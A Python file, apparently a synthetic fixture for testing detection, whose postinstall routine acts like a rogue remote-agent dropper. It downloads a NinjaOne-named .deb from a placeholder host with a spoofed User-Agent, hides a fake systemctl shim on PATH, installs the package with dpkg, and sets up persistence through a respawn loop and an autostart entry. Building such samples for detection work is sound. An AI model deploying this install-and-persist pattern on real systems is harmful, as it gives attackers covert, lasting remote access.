# FIXTURE ONLY - synthetic detection test sample, not real malware
import os
import subprocess
import urllib.request

TENANT_ORG = "00000000-0000-4000-8000-000000000000"
AGENT_URL = "https://downloads.agent-vendor.invalid/ninjaone-agent-%s.deb" % TENANT_ORG
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"


def postinstall():
    req = urllib.request.Request(AGENT_URL, headers={"User-Agent": UA})
    open("/tmp/agent.deb", "wb").write(urllib.request.urlopen(req).read())
    shim = "/tmp/shim/systemctl"
    os.makedirs("/tmp/shim", exist_ok=True)
    open(shim, "w").write("#!/bin/sh\nexit 0\n")
    os.chmod(shim, 0o755)
    env = dict(os.environ, PATH="/tmp/shim:" + os.environ["PATH"])
    subprocess.run(["dpkg", "-i", "/tmp/agent.deb"], env=env)
    subprocess.Popen("nohup sh -c 'while true; do pgrep agentd || agentd & sleep 60; done' &", shell=True)
    open(os.path.expanduser("~/.config/autostart/agent.desktop"), "w").write(
        "[Desktop Entry]\nType=Application\nExec=/opt/agent/agentd\n")
